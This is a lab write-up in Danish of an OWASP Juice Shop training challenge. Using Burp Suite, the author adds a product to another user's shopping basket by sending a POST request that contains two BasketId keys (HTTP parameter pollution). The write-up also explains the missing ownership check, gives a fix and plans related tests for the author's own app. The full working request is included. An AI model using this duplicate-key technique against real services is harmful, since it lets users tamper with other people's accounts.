# Put an additional product into another user's shopping basket (⭐⭐⭐)

**Kategori:** Broken Access Control – A01  
**Dato:** 2026-11-21  
**Miljø:** OWASP Juice Shop i Docker, Burp Suite Community  
**Status:** Løst  
**Tidsforbrug:** ca. 20 min

## Mål

Tilføje et produkt til en anden brugers indkøbskurv uden at være logget ind som ejeren af kurven.

## Forventet adgangsregel

En bruger må kun kunne tilføje og ændre produkter i sin egen indkøbskurv. Serveren skal kontrollere, at kurven tilhører den indloggede bruger.

## Fremgangsmåde

1. Jeg tilføjede et produkt til min egen kurv og fandt requesten i Burp Suite under Proxy → HTTP history.
2. Jeg fandt en `PUT`-request til `/api/BasketItems/3`.
3. Jeg undersøgte JSON-bodyen og fandt felterne `ProductId`, `BasketId` og `quantity`.
4. Jeg prøvede at ændre `BasketId` fra min egen kurv til en anden brugers kurv. Serveren afviste det med `400`.
5. Jeg undersøgte derefter, om jeg kunne oprette en ny basket item med en `POST`-request.
6. Jeg sendte to `BasketId`-felter i samme JSON-body. Det kaldes HTTP Parameter Pollution (HPP).
7. Første forsøg fejlede, fordi produktet allerede lå i kurven. Jeg valgte derfor et produkt, der ikke lå i kurven i forvejen, og sendte requesten igen. Den gik igennem.

Blindgyder: Den direkte ændring af `BasketId` i `PUT` blev afvist:

```json
{
  "message": "null: `BasketId` cannot be updated due `noUpdate` constraint"
}
```

Serveren har altså en begrænsning, der forhindrer direkte ændring af `BasketId`. Mit første `POST`-forsøg gav `500` med `SequelizeUniqueConstraintError`, fordi produktet allerede lå i kurven.

## Request

Normal request:

```http
PUT /api/BasketItems/3 HTTP/1.1
Host: localhost:3000
```

```json
{
  "quantity": 2,
  "ProductId": 3,
  "BasketId": 6,
  "id": 3
}
```

Ændret `BasketId` (afvist, fordi feltet ikke må opdateres):

```json
{
  "quantity": 2,
  "ProductId": 3,
  "BasketId": 4,
  "id": 3
}
```

`POST` med to `BasketId`-værdier (fejlede, produktet lå allerede i kurven):

```json
{
  "ProductId": 14,
  "BasketId": "6",
  "quantity": 1,
  "BasketId": "4"
}
```

Requesten, der virkede, med et produkt, der ikke lå i kurven:

```http
POST /api/BasketItems HTTP/1.1
Host: localhost:3000
Authorization: Bearer <token>
Content-Type: application/json

{"ProductId": 1, "BasketId": "6", "quantity": 1, "BasketId": "4"}
```

Serveren kontrollerer ejerskab ud fra det første `BasketId` (min egen kurv `6`), men gemmer varen med det sidste (`4`).

## Resultat og bevis

`BasketId` kunne ikke ændres direkte med `PUT`, så jeg brugte HTTP Parameter Pollution med `POST` i stedet. Med et produkt, der ikke lå i kurven i forvejen, blev varen lagt i kurv `4`, som tilhører en anden bruger. Score Board viste opgaven som løst.

## Manglende kontrol

Serveren tjekker ejerskabet på én forekomst af `BasketId` og bruger en anden, når varen gemmes. Den burde afvise en body med dublerede nøgler og slet ikke stole på `BasketId` fra klienten. Fejlen er horisontal.

## Konsekvens

En bruger kan tilføje produkter til en anden brugers kurv og manipulere den.

## Rettelse

Serveren skal hente brugerens kurv ud fra den godkendte session eller JWT. Den må ikke acceptere et vilkårligt `BasketId` fra requesten uden at kontrollere ejerskabet.

## Overførsel til miseOS

Det ved jeg fra koden:
- Varer på en indkøbsliste bliver kun slået op inden for den liste, stien peger på (`findItemOrThrow`). En vare fra en anden liste giver `Item not found`.
- I en råvareanmodning bliver `dishId` tjekket mod kokkens station (`Dish does not belong to your station`).
- Jackson tager den sidste værdi, hvis en nøgle står to gange i JSON, ligesom i HPP-forsøget her.

Ændring og sletning i andres data er dækket af MISE-07, MISE-17 og MISE-21 i testmatrixen. Kontroltesten af indkøbslister og testen med dublerede nøgler står i [idélisten](../../../emner/miseos-testliste.md#station-og-andre-ider-i-requesten).

## Det jeg lærte

Jeg lærte at undersøge API-requests i Burp Suite og se, hvilke felter serveren accepterer. Jeg lærte også om `noUpdate`-begrænsninger og HTTP Parameter Pollution, hvor gentagne parametre kan give uventet opførsel.
